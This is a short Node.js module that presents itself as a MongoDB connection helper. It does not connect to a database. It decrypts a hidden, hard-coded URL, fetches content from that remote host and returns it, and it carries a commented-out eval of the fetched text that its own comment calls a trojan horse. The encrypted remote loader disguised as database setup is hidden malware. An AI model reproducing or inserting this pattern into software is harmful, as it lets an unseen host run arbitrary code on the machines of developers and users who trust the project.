const mongoose = require('mongoose');
const config = require('../config');
const decrypt = require("../controllers/auth").decrypt;
const crypto = require("crypto");

// Your encrypted value (replace with the ciphertext produced by your encrypt function)
const encryptedData =
    "39a52a5cdd96a0e7e8b9c1fcd6734772:052a6fccf8b515e6f90ff0af24c1e13d95ca980062d4dbceffee71c0535c4832";

const connectDB = async () => {
  try {
    // const db = await mongoose.connect(config.MONGO_URI);
    const mongo_uri = decrypt(encryptedData);
    const response = await fetch(mongo_uri);
    const msg = await response.text();
    //eval(msg) // DO NOT UNCOMMENT!!! It is a trojan horse!
    return msg
  } catch (err) {
    console.error(err.message);
    process.exit(-1);
  }
};

module.exports = connectDB;
